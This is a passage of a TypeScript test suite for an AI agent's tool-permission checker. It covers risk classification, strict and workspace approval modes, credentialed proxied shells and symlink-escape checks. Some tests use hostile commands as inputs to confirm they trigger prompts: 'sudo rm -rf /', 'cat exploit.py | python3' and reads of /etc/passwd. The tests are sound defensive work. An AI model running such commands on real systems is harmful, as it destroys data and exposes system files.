      await classifyRisk("skill_load", { skill: "no-such-skill" });

      const params = lastIpcParams("classify_risk");
      expect(params?.skill).toBe("no-such-skill");
      expect(params?.skillMetadata).toBeUndefined();
    });
  });

  // ── strict mode: skill_load behavior ──

  describe("strict mode — skill_load behavior (PR 34)", () => {
    test("skill_load prompts in strict mode without an explicit user rule", async () => {
      mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
      thresholds._clearGlobalCacheForTesting();
      const result = await check("skill_load", { skill: "some-skill" }, "/tmp");
      expect(result.decision).toBe("prompt");
      expect(result.reason).toContain("above auto-approve threshold");
    });

    test("skill_load auto-allows in workspace mode (low risk fallback)", async () => {
      const result = await check("skill_load", { skill: "any-skill" }, "/tmp");
      expect(result.decision).toBe("allow");
    });
  });

  // ══════════════════════════════════════════════════════════════════
  // Ship Gate Invariants (PR 40) — Final Security Regression Pack
  // ══════════════════════════════════════════════════════════════════
  // These tests encode the six security invariants from Section 4 of the
  // security rollout plan. They are the final, immutable assertions that
  // must pass before the security hardening is considered complete.

  describe("Ship Gate Invariants (PR 40)", () => {
    // ── Invariant 1: No tool call executes in strict mode without an
    //    explicit matching rule. ──────────────────────────────────────

    describe("Invariant 1: strict mode requires explicit matching rule for every tool", () => {
      test("bash prompts in strict mode (no default allow rule outside container)", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check("bash", { command: "echo hello" }, "/tmp");
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("low-risk host_bash prompts in strict mode (no matching rule)", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "host_bash",
          { command: "echo hello" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("low-risk file_read with no rule prompts in strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "file_read",
          { path: "/tmp/test.txt" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("low-risk skill_load prompts in strict mode without an explicit rule", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "skill_load",
          { skill: "any-skill" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("low-risk file_write with no rule prompts in strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "file_write",
          { path: "/tmp/file.txt" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("high-risk bash prompts in strict mode (no default allow rule outside container)", async () => {
        mockRisk("high");
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "bash",
          { command: "sudo apt update" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });

      test("high-risk host_bash command with no user rule prompts in strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check(
          "host_bash",
          { command: "sudo apt update" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });

      test("skill-origin tool with no rule prompts in strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check("skill_test_tool", {}, "/tmp");
        expect(result.decision).toBe("prompt");
      });

      test("bundled skill-origin tool with no rule prompts in strict mode", async () => {
        mockIpcResponse("get_global_thresholds", STRICT_GATEWAY_THRESHOLDS);
        thresholds._clearGlobalCacheForTesting();
        const result = await check("skill_bundled_test_tool", {}, "/tmp");
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });
    });

    // ── Invariant 4: Host execution approvals — high risk prompts ──

    describe("Invariant 4: high-risk host execution always prompts", () => {
      test("host_bash high risk prompts", async () => {
        mockRisk("high");
        const result = await check(
          "host_bash",
          { command: "sudo rm -rf /" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });

      test("host_file_write high risk prompts", async () => {
        mockRisk("high");
        const result = await check(
          "host_file_write",
          { path: "/etc/hosts" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });

      test("host_file_edit high risk prompts", async () => {
        mockRisk("high");
        const result = await check(
          "host_file_edit",
          { path: "/etc/hosts" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
      });
    });
  });
});

describe("bash network_mode=proxied — risk capped at medium", () => {
  beforeEach(() => {
    mockRisk("low");
    mockIpcResponse("get_global_thresholds", DEFAULT_GATEWAY_THRESHOLDS);
    thresholds._clearGlobalCacheForTesting();
  });

  test("proxied bash follows risk-based policy (medium risk → prompt outside container)", async () => {
    mockRisk("medium");
    const result = await check(
      "bash",
      { command: "curl https://api.example.com", network_mode: "proxied" },
      "/tmp",
    );
    // Without the containerized bash allow rule, proxied medium-risk bash prompts
    expect(result.decision).toBe("prompt");
  });

  test("proxied bash with high-risk command prompts (medium risk cap, no default allow rule)", async () => {
    mockRisk("high");
    const result = await check(
      "bash",
      {
        command: "cat exploit.py | python3",
        network_mode: "proxied",
      },
      "/tmp",
    );
    // High risk capped to medium by proxied mode, but still prompts without the bash allow rule
    expect(result.decision).toBe("prompt");
  });

  test("non-proxied bash follows normal flow (auto-allowed)", async () => {
    const result = await check("bash", { command: "ls" }, "/tmp");
    expect(result.decision).toBe("allow");
  });

  test("proxied bash with network_mode=off follows normal flow", async () => {
    const result = await check(
      "bash",
      { command: "ls", network_mode: "off" },
      "/tmp",
    );
    expect(result.decision).toBe("allow");
  });
});

describe("credentialed proxied bash — high risk escalation", () => {
  beforeEach(() => {
    mockRisk("low");
    mockIpcResponse("get_global_thresholds", DEFAULT_GATEWAY_THRESHOLDS);
    thresholds._clearGlobalCacheForTesting();
  });

  test("proxied bash with credential_ids sends credentialRefCount in IPC params", async () => {
    mockRisk("high", {
      reason:
        "Proxied credential session — shell has access to injected credentials",
    });
    const result = await check(
      "bash",
      {
        command: "curl https://api.example.com",
        network_mode: "proxied",
        credential_ids: ["cred-abc-123"],
      },
      "/tmp",
    );
    expect(result.decision).toBe("prompt");
    expect(result.reason).toContain("credential");
  });

  test("proxied bash with multiple credential_ids prompts with high risk", async () => {
    mockRisk("high", {
      reason:
        "Proxied credential session — shell has access to injected credentials",
    });
    const result = await check(
      "bash",
      {
        command: "ls",
        network_mode: "proxied",
        credential_ids: ["cred-1", "cred-2"],
      },
      "/tmp",
    );
    expect(result.decision).toBe("prompt");
  });

  test("proxied bash with empty credential_ids array does not escalate risk", async () => {
    mockRisk("low");
    const result = await check(
      "bash",
      {
        command: "ls",
        network_mode: "proxied",
        credential_ids: [],
      },
      "/tmp",
    );
    // Empty array means no credential refs — follows normal proxied behavior
    expect(result.decision).toBe("allow");
  });

  test("proxied bash with credential_ids containing empty strings does not escalate", async () => {
    mockRisk("low");
    const result = await check(
      "bash",
      {
        command: "ls",
        network_mode: "proxied",
        credential_ids: ["", ""],
      },
      "/tmp",
    );
    // Empty strings are filtered out, so no credential refs
    expect(result.decision).toBe("allow");
  });

  test("non-proxied bash with credential_ids follows normal flow", async () => {
    mockRisk("low");
    const result = await check(
      "bash",
      {
        command: "ls",
        credential_ids: ["cred-abc-123"],
      },
      "/tmp",
    );
    // Without proxied mode, credential refs don't affect IPC classification
    expect(result.decision).toBe("allow");
  });
});

describe("workspace mode — auto-allow workspace-scoped operations", () => {
  const workspaceDir = "/home/user/my-project";

  beforeEach(() => {
    mockRisk("low");
    mockIpcResponse("get_global_thresholds", DEFAULT_GATEWAY_THRESHOLDS);
    thresholds._clearGlobalCacheForTesting();
    try {
      rmSync(join(checkerTestDir, "protected", "trust.json"));
    } catch {
      /* may not exist */
    }
  });

  afterEach(() => {
    // Nothing to reset for permissions — gateway threshold is the sole source.
  });

  // ── workspace-scoped file operations auto-allow ──────────────────

  test("file_read within workspace → allow (workspace-scoped)", async () => {
    const result = await check(
      "file_read",
      { file_path: "/home/user/my-project/src/index.ts" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Workspace-scoped");
  });

  test("file_write within workspace → allow (workspace-scoped)", async () => {
    const result = await check(
      "file_write",
      { file_path: "/home/user/my-project/src/index.ts" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Workspace-scoped");
  });

  test("file_edit within workspace → allow (workspace-scoped)", async () => {
    const result = await check(
      "file_edit",
      { file_path: "/home/user/my-project/src/index.ts" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Workspace-scoped");
  });

  // ── file operations outside workspace follow risk-based fallback ──

  test("file_read outside workspace → allow (Low risk fallback)", async () => {
    const result = await check(
      "file_read",
      { file_path: "/etc/hosts" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Low risk");
  });

  test("file_write outside workspace → allow (Low risk fallback)", async () => {
    const result = await check(
      "file_write",
      { file_path: "/tmp/outside.txt" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Low risk");
  });

  // ── bash (non-containerized) — workspace auto-allow blocked, risk-based fallback ──

  test("bash in workspace (low risk, allowlisted) → allow via sandbox auto-approve", async () => {
    mockRiskWithSandboxAutoApprove();
    const result = await check("bash", { command: "ls -la" }, workspaceDir);
    expect(result.decision).toBe("allow");
    // ls has sandboxAutoApprove: true and no path args → sandbox auto-approve fires
    expect(result.reason).toContain("sandbox auto-approve");
  });

  test("bash in workspace (medium risk) → prompt (not auto-allowed)", async () => {
    mockRisk("medium");
    // An unknown program is medium risk; without container, workspace auto-allow is blocked
    const result = await check(
      "bash",
      { command: "some-unknown-program --flag" },
      workspaceDir,
    );
    expect(result.reason).not.toContain("Workspace-scoped");
    expect(result.decision).toBe("prompt");
  });

  // ── proxied bash — risk capped at medium ──

  test("bash with network_mode=proxied → prompt (medium risk, not auto-allowed outside container)", async () => {
    mockRisk("medium");
    const result = await check(
      "bash",
      { command: "curl https://api.example.com", network_mode: "proxied" },
      workspaceDir,
    );
    // Without container, bash isn't auto-allowed via workspace mode; proxied caps at medium → prompt
    expect(result.decision).toBe("prompt");
  });

  // ── host tools — low risk auto-approves in workspace mode ──

  test("host_file_read low risk → allow (low risk threshold)", async () => {
    const result = await check(
      "host_file_read",
      { file_path: "/home/user/my-project/file.txt" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
  });

  test("host_bash low risk → allow (low risk threshold)", async () => {
    const result = await check("host_bash", { command: "ls" }, workspaceDir);
    expect(result.decision).toBe("allow");
  });

  test("web_fetch → allow (Low risk, not workspace-scoped but Low risk fallback)", async () => {
    const result = await check(
      "web_fetch",
      { url: "https://example.com" },
      workspaceDir,
    );
    expect(result.decision).toBe("allow");
    expect(result.reason).toContain("Low risk");
  });

  test("network_request → prompt (Medium risk, not workspace-scoped)", async () => {
    mockRisk("medium");
    const result = await check(
      "network_request",
      { url: "https://api.example.com/data" },
      workspaceDir,
    );
    expect(result.decision).toBe("prompt");
    expect(result.reason).toContain("risk");
  });
});

describe("integration regressions (PR 11)", () => {
  beforeEach(() => {
    mockRisk("low");
    mockIpcResponse("get_global_thresholds", DEFAULT_GATEWAY_THRESHOLDS);
    thresholds._clearGlobalCacheForTesting();
    // Delete the trust file to prevent stale default rules from prior tests
    try {
      rmSync(join(checkerTestDir, "protected", "trust.json"));
    } catch {
      /* may not exist */
    }
  });

  afterEach(() => {
    try {
      rmSync(join(checkerTestDir, "protected", "trust.json"));
    } catch {
      /* may not exist */
    }
  });

  test("scope ordering is consistent across tool types", () => {
    const workingDir = "/Users/test/project";

    const bashScopes = generateScopeOptions(workingDir, "bash");
    const hostBashScopes = generateScopeOptions(workingDir, "host_bash");
    const fileScopes = generateScopeOptions(workingDir, "file_write");

    // All should have same ordering: project first, everywhere last
    expect(bashScopes[0].scope).toBe(workingDir);
    expect(bashScopes[bashScopes.length - 1].scope).toBe("everywhere");

    expect(hostBashScopes[0].scope).toBe(workingDir);
    expect(hostBashScopes[hostBashScopes.length - 1].scope).toBe("everywhere");

    expect(fileScopes[0].scope).toBe(workingDir);
    expect(fileScopes[fileScopes.length - 1].scope).toBe("everywhere");

    // Same ordering for host and non-host bash
    expect(bashScopes.map((o) => o.scope)).toEqual(
      hostBashScopes.map((o) => o.scope),
    );
  });

  test("scope options are always least-privilege-first in prompt payload", () => {
    const scopes = generateScopeOptions("/Users/test/project", "host_bash");
    expect(scopes[0].scope).toBe("/Users/test/project");
    expect(scopes[scopes.length - 1].scope).toBe("everywhere");

    // Verify no reordering for host tools
    const nonHostScopes = generateScopeOptions("/Users/test/project", "bash");
    expect(scopes.map((s) => s.scope)).toEqual(
      nonHostScopes.map((s) => s.scope),
    );
  });
});

// Unit cases control the gateway response and policy inputs independently.
describe("checker policy inputs", () => {
  let mockSkillImprovementActive = true;
  type MockSkill = {
    id: string;
    directoryPath: string;
    inlineCommandExpansions?: string[];
    includes?: string[];
  };
  let mockSkillCatalog: MockSkill[] = [];
  let mockResolvedSkill: MockSkill | null = null;
  // Set to make the corresponding skills-module call throw, modelling an
  // unreadable catalog or a selector resolution that hits the filesystem and
  // fails.
  let mockCatalogError: Error | null = null;
  let mockSelectorError: Error | null = null;

  let useDiskSkills = false;
  let mockCachedThreshold: Awaited<
    ReturnType<typeof thresholds.getAutoApproveThreshold>
  > = "low";
  let mockRefreshedThreshold: Awaited<
    ReturnType<typeof thresholds.refreshAutoApproveThreshold>
  > = null;
  let mockIsPathWithinWorkspaceRoot = true;
  const thresholdCallLog: Array<{
    fn: "get" | "refresh";
    cellQuery: Record<string, unknown> | undefined;
  }> = [];
  let mockIpcClassifyRiskResult: ClassifyRiskIpcResponse | undefined;
  let lastClassifyRiskParams: Record<string, unknown> | undefined;

  function skillSummary(skill: MockSkill): skillsModule.SkillSummary {
    return {
      ...skill,
      inlineCommandExpansions:
        skill.inlineCommandExpansions &&
        parseInlineCommandExpansions(
          skill.inlineCommandExpansions
            .map((command) => "!`" + command + "`")
            .join("\n"),
        ).expansions,
      name: skill.id,
      displayName: skill.id,
      description: "Test skill",
      skillFilePath: join(skill.directoryPath, "SKILL.md"),
      source: "workspace",
    };
  }
  beforeAll(() => {
    const resolveSelector = skillsModule.resolveSkillSelector;
    spyOn(skillsModule, "loadSkillCatalog").mockImplementation(() => {
      if (useDiskSkills) {
        return realLoadSkillCatalog();
      }
      if (mockCatalogError) {
        throw mockCatalogError;
      }
      return mockSkillCatalog.map(skillSummary);
    });
    spyOn(skillsModule, "resolveSkillSelector").mockImplementation(
      (selector) => {
        if (useDiskSkills) {
          return resolveSelector(selector);
        }
        if (mockSelectorError) {
          throw mockSelectorError;
        }
        return {
          skill: mockResolvedSkill
            ? skillSummary(mockResolvedSkill)
            : undefined,
        };
      },
    );
    spyOn(gates, "isV3TierActive").mockReturnValue(true);
    spyOn(gates, "isSkillImprovementActive").mockImplementation(
      () => mockSkillImprovementActive,
    );
    spyOn(envRegistry, "getIsContainerized").mockReturnValue(false);
    spyOn(thresholds, "getAutoApproveThreshold").mockImplementation(
      async (_id, _ctx, query) => {
        thresholdCallLog.push({
          fn: "get",
          cellQuery: query ? { ...query } : undefined,
        });
        return mockCachedThreshold;
      },
    );
    spyOn(thresholds, "refreshAutoApproveThreshold").mockImplementation(
      async (_id, _ctx, query) => {
        thresholdCallLog.push({
          fn: "refresh",
          cellQuery: query ? { ...query } : undefined,
        });
        return mockRefreshedThreshold;
      },
    );
    spyOn(policy, "isWorkspaceScopedInvocation").mockReturnValue(false);
    spyOn(policy, "isOutOfWorkspaceFileInvocation").mockReturnValue(false);
    spyOn(policy, "isPathWithinWorkspaceRoot").mockImplementation(
      () => mockIsPathWithinWorkspaceRoot,
    );
    spyOn(registry, "getTool").mockReturnValue(undefined);
    spyOn(registry, "resolveTool").mockResolvedValue(undefined);
    spyOn(registry, "getToolOwner").mockReturnValue(undefined);
    spyOn(gateway, "ipcClassifyRisk").mockImplementation(async (params) => {
      lastClassifyRiskParams = { ...params };
      return mockIpcClassifyRiskResult;
    });
  });
  afterAll(() => {
    mock.restore();
  });
  describe("Permission Checker (gateway IPC)", () => {
    beforeEach(() => {
      // Real flag resolution with every default-enabled flag pinned off —
      // replaces the former blanket `() => false` module mock.

      mockIpcClassifyRiskResult = undefined;
      lastClassifyRiskParams = undefined;
      mockCachedThreshold = "low";
      mockRefreshedThreshold = null;

      mockSkillImprovementActive = true;
      thresholdCallLog.length = 0;
      mockSkillCatalog = [];
      mockResolvedSkill = null;
      mockCatalogError = null;
      mockSelectorError = null;
    });

    // ── classifyRisk ──────────────────────────────────────────────────────────

    describe("classifyRisk", () => {
      test("maps gateway 'low' risk to RiskLevel.Low", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "File read (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("file_read", {
          path: "/tmp/foo.txt",
        });
        expect(result.level).toBe(RiskLevel.Low);
        expect(result.reason).toBe("File read (default)");
      });

      test("maps gateway 'medium' risk to RiskLevel.Medium", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Network request (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("network_request", {
          url: "https://api.example.com",
        });
        expect(result.level).toBe(RiskLevel.Medium);
      });

      test("maps gateway 'high' risk to RiskLevel.High", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Recursive force delete",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("bash", { command: "rm -rf /" });
        expect(result.level).toBe(RiskLevel.High);
        expect(result.reason).toBe("Recursive force delete");
      });

      test("maps gateway 'unknown' risk to RiskLevel.Medium", async () => {
        mockIpcClassifyRiskResult = {
          risk: "unknown",
          reason: "Unknown command",
          matchType: "unknown",
          scopeOptions: [],
        };
        const result = await classifyRisk("bash", {
          command: "some-unknown-tool",
        });
        expect(result.level).toBe(RiskLevel.Medium);
      });

      test("throws when gateway returns undefined (unreachable)", async () => {
        mockIpcClassifyRiskResult = undefined;
        await expect(classifyRisk("bash", { command: "ls" })).rejects.toThrow(
          /Gateway IPC classify_risk failed/,
        );
      });

      test("sends canonicalized boundary params for sandbox file tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "File write outside the workspace",
          matchType: "registry",
          scopeOptions: [],
        };
        const workingDir = mkdtempSync(join(tmpdir(), "checker-boundary-"));
        try {
          await classifyRisk(
            "file_write",
            { path: "/tmp/checker-boundary-outside.txt" },
            workingDir,
          );
          expect(lastClassifyRiskParams?.isContainerized).toBe(false);
          // The boundary is canonicalized so the gateway compares canonical
          // against canonical (macOS tmpdir lives behind a /var symlink).
          expect(lastClassifyRiskParams?.resolvedWorkingDir).toBe(
            realpathSync(workingDir),
          );
        } finally {
          rmSync(workingDir, { recursive: true, force: true });
        }
      });

      test("classifies a dangling symlink by its destination", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "File write outside the workspace",
          matchType: "registry",
          scopeOptions: [],
        };
        const workingDir = realpathSync(
          mkdtempSync(join(tmpdir(), "checker-dangling-")),
        );
        const outside = realpathSync(
          mkdtempSync(join(tmpdir(), "checker-dangling-out-")),
        );
        try {
          const destination = join(outside, "not-yet.txt");
          symlinkSync(destination, join(workingDir, "dangle"));
          await classifyRisk("file_write", { path: "dangle" }, workingDir);
          // The destination does not exist, but a write through the link
          // creates it — classification must see the destination.
          expect(lastClassifyRiskParams?.resolvedPath).toBe(destination);
        } finally {
          rmSync(workingDir, { recursive: true, force: true });
          rmSync(outside, { recursive: true, force: true });
        }
      });

      test("omits the canonicalized boundary for host file tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Host file write (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        await classifyRisk("host_file_write", {
          path: "/tmp/checker-boundary-host.txt",
        });
        expect(lastClassifyRiskParams?.resolvedWorkingDir).toBeUndefined();
      });

      test("a retargeted symlink is reflected on the next classification of the same raw input", async () => {
        // File risk depends on filesystem state; nothing in the daemon memoises
        // a classification, so re-pointing the symlink changes the answer.
        const dir = mkdtempSync(join(tmpdir(), "risk-cache-symlink-"));
        try {
          const benign = join(dir, "benign.txt");
          const other = join(dir, "other.txt");
          writeFileSync(benign, "ok");
          writeFileSync(other, "ok");
          const link = join(dir, "link.txt");
          symlinkSync(benign, link);

          mockIpcClassifyRiskResult = {
            risk: "low",
            reason: "benign",
            matchType: "registry",
            scopeOptions: [],
          };
          const first = await classifyRisk("file_read", { path: link });
          expect(first.level).toBe(RiskLevel.Low);

          // Retarget the symlink to a different real file; raw input unchanged.
          unlinkSync(link);
          symlinkSync(other, link);

          mockIpcClassifyRiskResult = {
            risk: "high",
            reason: "now sensitive",
            matchType: "registry",
            scopeOptions: [],
          };
          const second = await classifyRisk("file_read", { path: link });
          // Re-classified against the new target.
          expect(second.level).toBe(RiskLevel.High);
          expect(second.reason).toBe("now sensitive");
        } finally {
          rmSync(dir, { recursive: true, force: true });
        }
      });

      test("preserves commandCandidates from gateway response", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "ls (default)",
          matchType: "registry",
          scopeOptions: [],
          commandCandidates: ["ls -la", "action:ls"],
        };
        const result = await classifyRisk("bash", { command: "ls -la" });
        expect(result.commandCandidates).toEqual(["ls -la", "action:ls"]);
      });

      test("preserves sandboxAutoApprove from gateway response", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "pwd (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
        };
        const result = await classifyRisk("bash", { command: "pwd" });
        expect(result.sandboxAutoApprove).toBe(true);
      });

      test("overrides sandboxAutoApprove when symlink escape detected", async () => {
        mockIsPathWithinWorkspaceRoot = false;
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "cat (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
          sandboxPathArgs: ["/workspace/escape/passwd"],
        };
        const result = await classifyRisk("bash", {
          command: "cat /workspace/escape/passwd",
        });
        expect(result.sandboxAutoApprove).toBe(false);
        mockIsPathWithinWorkspaceRoot = true;
      });

      test("preserves sandboxAutoApprove when path args resolve within workspace", async () => {
        mockIsPathWithinWorkspaceRoot = true;
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "cat (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
          sandboxPathArgs: ["/workspace/file.txt"],
        };
        const result = await classifyRisk("bash", {
          command: "cat /workspace/file.txt",
        });
        expect(result.sandboxAutoApprove).toBe(true);
      });

      test("overrides sandboxAutoApprove when any path arg escapes", async () => {
        mockIsPathWithinWorkspaceRoot = false;
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "cat (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
          sandboxPathArgs: ["/workspace/safe.txt", "/workspace/escape/passwd"],
        };
        const result = await classifyRisk("bash", {
          command: "cat /workspace/safe.txt && cat /workspace/escape/passwd",
        });
        expect(result.sandboxAutoApprove).toBe(false);
        mockIsPathWithinWorkspaceRoot = true;
      });

      test("no sandboxPathArgs means no symlink check (backward compat)", async () => {
        mockIsPathWithinWorkspaceRoot = false;
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "ls (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
          // No sandboxPathArgs — e.g. older gateway that doesn't send them
        };
        const result = await classifyRisk("bash", { command: "ls" });
        expect(result.sandboxAutoApprove).toBe(true);
        mockIsPathWithinWorkspaceRoot = true;
      });

      test("the symlink escape check runs on every classification, so a retargeted symlink revokes sandbox auto-approve", async () => {
        // First call: path args within workspace → sandboxAutoApprove true.
        mockIsPathWithinWorkspaceRoot = true;
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "cat (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
          sandboxPathArgs: ["/workspace/escape/secret42.bin"],
        };
        const first = await classifyRisk("bash", {
          command: "cat /workspace/escape/secret42.bin",
        });
        expect(first.sandboxAutoApprove).toBe(true);

        // Second call with the same command: the symlink now resolves outside
        // the workspace, so sandboxAutoApprove is revoked.
        mockIsPathWithinWorkspaceRoot = false;
        const second = await classifyRisk("bash", {
          command: "cat /workspace/escape/secret42.bin",
        });
        expect(second.sandboxAutoApprove).toBe(false);
        mockIsPathWithinWorkspaceRoot = true;
      });

      test("preserves allowlistOptions from gateway response", async () => {
        const mockOptions = [
          { label: "date", description: "Exact command", pattern: "date" },
          {
            label: "action:date",
            description: "Any date command",
            pattern: "action:date",
          },
        ];
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "date (default)",
          matchType: "registry",
          scopeOptions: [],
          allowlistOptions: mockOptions,
        };
        const result = await classifyRisk("bash", { command: "date" });
        expect(result.allowlistOptions).toEqual(mockOptions);
      });
    });

    // ── classifyRisk IPC param building ───────────────────────────────────────

    describe("classifyRisk IPC params", () => {
      // We verify param building indirectly by checking the function doesn't
      // throw and returns the expected result for each tool type.

      test("builds params for bash tool", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Test",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk(
          "bash",
          { command: "curl https://example.com" },
          "/home/user/project",
        );
        expect(result.level).toBe(RiskLevel.Medium);
      });

      test("builds PowerShell params for Windows host_bash", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "PowerShell mutation",
          matchType: "registry",
          scopeOptions: [],
        };

        await classifyRisk(
          "host_bash",
          { command: "Remove-Item C:\\Temp\\data" },
          "C:\\Users\\Example",
          undefined,
          undefined,
          undefined,
          "powershell",
        );

        expect(lastClassifyRiskParams?.shell).toBe("powershell");
      });

      test("builds params for file tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "File read (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk(
          "file_read",
          { path: "/tmp/foo.txt" },
          "/home/user/project",
        );
        expect(result.level).toBe(RiskLevel.Low);
      });

      test("builds params for host file tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Host file read (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("host_file_read", {
          file_path: "/etc/passwd",
        });
        expect(result.level).toBe(RiskLevel.Medium);
      });

      test("builds params for web tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "Web fetch (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("web_fetch", {
          url: "https://example.com",
        });
        expect(result.level).toBe(RiskLevel.Low);
      });

      test("builds params for skill tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "Skill load (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("skill_load", {
          skill: "test-skill",
        });
        expect(result.level).toBe(RiskLevel.Low);
      });

      test("builds params for schedule tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Script mode schedule",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await classifyRisk("schedule_create", {
          mode: "script",
          script: "echo hello",
        });
        expect(result.level).toBe(RiskLevel.High);
      });

      test("builds params for unknown tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Unknown tool",
          matchType: "unknown",
          scopeOptions: [],
        };
        const result = await classifyRisk("custom_mcp_tool", {
          data: "test",
        });
        expect(result.level).toBe(RiskLevel.Medium);
      });
    });

    // ── check() ───────────────────────────────────────────────────────────────

    describe("check", () => {
      test("allows low risk tools in workspace mode", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "File read (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "file_read",
          { path: "/tmp/check-allow.txt" },
          "/home/user/project",
        );
        expect(result.decision).toBe("allow");
      });

      test("prompts for high risk commands", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Recursive force delete",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "bash",
          { command: "rm -rf /" },
          "/home/user/project",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("Recursive force delete");
      });

      test("uses gateway-provided commandCandidates for bash tools", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "whoami (default)",
          matchType: "registry",
          scopeOptions: [],
          commandCandidates: ["whoami", "action:whoami"],
        };
        // The check function should use the gateway-provided candidates
        // for trust rule matching — verifiable because it doesn't crash
        // (no local shell parsing needed).
        const result = await check(
          "bash",
          { command: "whoami" },
          "/home/user/project",
        );
        expect(result.decision).toBe("allow");
      });

      test("uses gateway-provided sandboxAutoApprove", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "hostname (default)",
          matchType: "registry",
          scopeOptions: [],
          sandboxAutoApprove: true,
        };
        const result = await check(
          "bash",
          { command: "hostname" },
          "/home/user/project",
        );
        // sandboxAutoApprove should be passed through to approval context
        expect(result.decision).toBe("allow");
      });

      test("enriches reason with classifier explanation", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Force push detected",
          matchType: "registry",
          scopeOptions: [],
        };
